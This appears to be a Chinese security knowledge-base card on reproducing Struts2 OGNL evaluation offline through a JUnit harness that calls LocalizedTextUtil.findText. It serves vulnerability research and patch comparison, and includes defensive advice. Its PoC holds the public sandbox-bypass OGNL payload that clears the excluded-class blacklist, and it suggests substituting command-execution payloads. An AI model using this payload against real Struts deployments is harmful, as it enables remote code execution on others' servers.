---
id: code-analysis-vuln-discovery-struts-localizedtext-ognl-unit-test-harness
title: Struts2 OGNL 求值点离线单元测试复现：用 XWorkTestCase 容器 + OgnlValueStack/ActionContext 直调 LocalizedTextUtil.findText 缺失键回退，开关 allowStaticMethodAccess 对比沙箱与清黑名单绕过
type: scenario
domain: code-analysis
path: code-analysis/vuln-discovery
technique: struts-localizedtext-ognl-unit-test-harness
tags:
- java
- struts2
- ognl
- unit-test
- vuln-discovery
- dynamic-validation
- audit
- sandbox
- localized-text-util
cve: []
severity: info
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1407
  verified_at: '2026-12-20T05:09:06+08:00'
  notes: 已对照原文（翻译自 Sqreen 博客）核对：XWorkTestCase 容器取 OgnlUtil、OgnlValueStack 子类构造、ActionContext thread-local、findText 缺键回退、allowStaticMethodAccess 开关与 2.5.10→2.5.10.1 对比均与原文一致；PoC 为原文测试类等价整理（合并了原分行字符串，语义不变）；原文测试只验证到系统属性，未执行命令（卡内已注明）；未在本机复跑。
url: /docs/code-analysis/vuln-discovery/code-analysis-vuln-discovery-struts-localizedtext-ognl-unit-test-harness/
draft: false
kb_aliases:
- XWorkTestCase 复现 OGNL
- LocalizedTextUtil.findText 缺键求值
- Struts2 OGNL 单元测试复现
- Struts2 OGNL 沙箱离线验证
- allowStaticMethodAccess 单元测试
- OgnlValueStack 单元测试
- Struts2 审计本地验证
- 离线验证 OGNL 表达式求值
- S2-045 本地单元测试复现
---

## 一句话结论

不部署整套 Struts 应用也能离线复现 OGNL 求值点：JUnit 测试类继承 `XWorkTestCase`，从测试容器取 `OgnlUtil`，用容器里的 `XWorkConverter`/`CompoundRootAccessor`/`TextProvider` 构造 `OgnlValueStack` 并经 `ActionContext.setContext()` 放入 thread-local，然后调用 `LocalizedTextUtil.findText(某类, "不存在的键", locale, "%{payload}", new Object[0])`——资源键缺失时函数会把 defaultMessage 当模板做 `%{...}` OGNL 求值；切换 `OgnlUtil.setAllowStaticMethodAccess` 即可对比安全校验开/关，并用清 OgnlUtil 黑名单 + `DEFAULT_MEMBER_ACCESS` 的公开载荷验证绕过。

## 原理

- **为什么能离线**：`LocalizedTextUtil.findText(clazz, textKey, locale, defaultMessage, args)` 的求值行为只依赖 ActionContext（thread-local）里的 ValueStack/container 与 OgnlUtil 配置，不需要真实 HTTP 请求。原文依据 Java 文档与测试确认：找不到本地化键值时，`defaultMessage` 会被当作表达式求值（其中的 `%{...}` 走 OGNL）；连普通字符串（如 "hello"）也会作为缺键默认值原样返回。
- **为什么用 XWorkTestCase**：它自带的 DI container 能提供代码执行所需的绝大多数环境——`container.getInstance(OgnlUtil.class)` 拿到框架正在用的 `OgnlUtil`，还能取 `XWorkConverter`、`CompoundRootAccessor`、`TextProvider` 等组件，省去手工拼 OGNL 上下文；原文也用它把 OGNL 表达式"快速添加到项目单元测试中"迭代找可用表达式。
- **构造 ValueStack 的细节**：`OgnlValueStack` 构造器是 protected，需写子类（如 `MyValueStack`）调用 `super(xWorkConverter, compoundRootAccessor, textProvider, allowStaticMethodAccess)`；还要把 container 放进 stack 的 ctx（`stack.getContext().put(ActionContext.CONTAINER, container)`），否则表达式里的 `#context['com.opensymphony.xwork2.ActionContext.container']` 取不到容器；最后 `ActionContext.setContext(actionContext)` 存入 thread-local。
- **安全校验开关**：构造 ValueStack 后执行 `ognlUtil.setAllowStaticMethodAccess(Boolean.toString(allowStaticMethodAccess))`，于是同一表达式可对比：
  - `allowStaticMethodAccess=true` → `%{@java.lang.System@getProperty('os.name')}` 返回 `System.getProperty("os.name")`（求值成功）；
  - `false` → 同一表达式返回空串（被安全校验拦下）；
  - `false` + 公开绕过载荷 → `(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)` 赋给 `#_memberAccess`；从 `#context['com.opensymphony.xwork2.ActionContext.container']` 取 `OgnlUtil` 单例并 `getExcludedPackageNames().clear()`、`getExcludedClasses().clear()`；`#context.setMemberAccess(#dm)` → 再取系统属性成功。原因是排除集合是可变的 Set，可被表达式在运行时清空。
- **与线上漏洞的关系**：CVE-2017-5638（S2-045）线上触发时，defaultMessage 来自 Jakarta multipart 解析异常消息里回显的 Content-Type 头，且 `FileUploadInterceptor.intercept()` 仅在 `multiWrapper.hasErrors()` 且 Action 实现 `ValidationAware` 时才对每个错误调用 `findText`。本测试直接构造 findText 的 defaultMessage，验证的是 sink 的求值行为与沙箱开关，不覆盖 HTTP 入口可达性与触发条件（证据等级属局部/离线验证）。

## 触发条件

- 审计者在本地有对应版本的 struts2-core / xwork-core Maven 依赖，可运行 JUnit 测试（原文以 Struts 2.5.10 的 file-upload 示例项目为底，pom 里设 `struts2.version=2.5.10`）。
- 目标是验证"用户可控字符串进入 `LocalizedTextUtil.findText` 等缺键回退求值路径是否会被 OGNL 求值"，或对比不同版本/配置下的沙箱行为。
- 测试里使用的具体类（`@java.lang.System@getProperty`、`@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS`、`OgnlUtil` 等）取决于目标版本的依赖与 JDK。

## 利用步骤

1. 建一个带指定版本 struts2-core 依赖的 Maven 项目，写继承 `XWorkTestCase` 的测试类；`setUp()` 里 `ognlUtil = container.getInstance(OgnlUtil.class)`。
2. 写 `setupContext(boolean allowStaticMethodAccess)`：用 container 取 `XWorkConverter`、`CompoundRootAccessor`（`container.getInstance(PropertyAccessor.class, CompoundRoot.class.getName())`）、名为 "system" 的 `TextProvider`，通过 `OgnlValueStack` 子类构造 ValueStack 并 `container.inject(stack)`；`stack.getContext().put(ActionContext.CONTAINER, container)`；新建 `ActionContext`、`setValueStack`、`ActionContext.setContext(...)`；最后 `ognlUtil.setAllowStaticMethodAccess(Boolean.toString(allowStaticMethodAccess))`。
3. 写 `getMissingLocalizedText(defaultMessage)`：调用 `LocalizedTextUtil.findText(TestOgnl.class, "text_that_does_not_exists", Locale.getDefault(), defaultMessage, new Object[0])`。
4. 依次断言四种情况（见 PoC）：未知键原样返回、开关打开时系统属性可达、关闭时被拦返回空串、公开绕过后又可达——确认"缺键回退求值 + 沙箱开关 + 绕过"的闭环。
5. 要验证命令执行片段，把 `@java.lang.System@getProperty('os.name')` 换成 Runtime/ProcessBuilder 载荷（原文测试只验证到系统属性，未执行命令）；要对比补丁，改 pom 版本重跑。

## PoC

原文测试类核心代码（按原文原样整理）：

```java
public class TestOgnl extends XWorkTestCase {
    private OgnlUtil ognlUtil;

    @Override
    public void setUp() throws Exception {
        super.setUp();
        ognlUtil = container.getInstance(OgnlUtil.class);
        assertNotNull(ognlUtil); // first step : being able to initialize OgnlUtil class
    }

    @Test
    public void testBasicOgnl() {
        setupContext(true); // safety checks disabled
        // unknown localized key is returned as-is
        assertEquals("hello", getMissingLocalizedText("hello"));
    }

    @Test
    public void testGetSystemProperty_easyMode() {
        setupContext(true);
        assertEquals(System.getProperty("os.name"),
                getMissingLocalizedText("%{@java.lang.System@getProperty('os.name')}"));
    }

    @Test
    public void testGetSystemProperty_staticMethodDisabled() {
        setupContext(false); // safety checks on: blocked
        assertEquals("", getMissingLocalizedText("%{@java.lang.System@getProperty('os.name')}"));
    }

    @Test
    public void testGetSystemProperty_bypassStaticMethodCheck() {
        setupContext(false);
        // static method access disabled; reuse the available exploit to bypass
        String ognl = Stream.of(
                "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).",
                "(#_memberAccess?(#_memberAccess=#dm):",
                "((#container=#context['com.opensymphony.xwork2.ActionContext.container']).",
                "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).",
                "(#ognlUtil.getExcludedPackageNames().clear()).",
                "(#ognlUtil.getExcludedClasses().clear()).",
                "(#context.setMemberAccess(#dm)))).",
                "(@java.lang.System@getProperty('os.name'))"
        ).collect(Collectors.joining());
        assertEquals(System.getProperty("os.name"), getMissingLocalizedText("%{" + ognl + "}"));
    }

    private void setupContext(boolean allowStaticMethodAccess) {
        ValueStack valueStack = createValueStack(allowStaticMethodAccess);
        Map<String, Object> contextObjects = new HashMap<>();
        ActionContext actionContext = new ActionContext(contextObjects);
        actionContext.setValueStack(valueStack);
        ActionContext.setContext(actionContext); // action context is stored in a thread-local
    }

    private String getMissingLocalizedText(String defaultMessage) {
        return LocalizedTextUtil.findText(TestOgnl.class, "text_that_does_not_exists",
                Locale.getDefault(), defaultMessage, new Object[0]);
    }

    private OgnlValueStack createValueStack(boolean allowStaticMethodAccess) {
        OgnlValueStack stack = new MyValueStack(
                container.getInstance(XWorkConverter.class),
                (CompoundRootAccessor) container.getInstance(PropertyAccessor.class, CompoundRoot.class.getName()),
                container.getInstance(TextProvider.class, "system"), allowStaticMethodAccess);
        container.inject(stack);
        stack.getContext().put(ActionContext.CONTAINER, container); // 让 #context[...container] 可取
        ognlUtil.setAllowStaticMethodAccess(Boolean.toString(allowStaticMethodAccess));
        return stack;
    }

    // OgnlValueStack constructor is protected -> subclass to expose it
    private class MyValueStack extends OgnlValueStack {
        public MyValueStack(XWorkConverter xWorkConverter, CompoundRootAccessor compoundRootAccessor,
                            TextProvider textProvider, boolean allowStaticMethodAccess) {
            super(xWorkConverter, compoundRootAccessor, textProvider, allowStaticMethodAccess);
        }
    }
}
```

配合的 HTTP 侧触发探针（同一原文，用于确认线上请求确实走到 findText）：`Content-Type: %{('multipart/form-data')}` + 两个文件分片的 curl，详见 [[web-java-framework-struts2-s2-045-content-type-ognl-rce]] 的触发说明。

## 变体与关联

- 被本 harness 复现的线上漏洞与触发条件：[[web-java-framework-struts2-s2-045-content-type-ognl-rce]]（Content-Type 头入口）、[[web-java-framework-struts2-s2-046-multipart-filename-ognl-rce]]（filename 入口）。
- 沙箱黑名单机理与其它绕过：[[web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass]]。
- 同类"局部动态验证 harness"方法论：[[code-analysis-vuln-discovery-local-fuzzing-harness-function-extraction]]（AST 抽函数 + mock sink）。
- 变体：把 `LocalizedTextUtil.findText` 换成其它走 `%{...}` 求值的入口（如 redirect 变量、通配 result、参数/命名空间拼接等 S2 系列场景）时，可仿照本 harness 在不启动应用的前提下喂 payload 验证 sink 行为；原文未展开其它入口。

## 检测与防御

- 对审计/验证方：该 harness 可在本地对"用户可控字符串进入本地化消息缺键回退"的代码路径做快速验证/回归；改 pom 版本即可对比补丁前后行为（如修复版 2.5.10.1 改了 `FileUploadInterceptor.intercept` 的 findText 调用）。
- 对防御方：保持 OGNL 安全校验默认开启（`allowStaticMethodAccess=false`、excludedClasses/excludedPackageNames 生效）；原文指出把安全配置做成不可变（immutable）可挡掉绝大多数此类攻击——当前实现中排除集合是可被清空的 Set。
- 局限：单元测试只证明 findText 这个 sink 会求值，不能证明线上可达——线上还需要 multipart 上传入口产生解析错误（`hasErrors()`）且 Action 实现 `ValidationAware` 才会调用 findText。
- 合规提醒：仅用于自有环境/授权审计；不要在生产环境执行命令载荷。
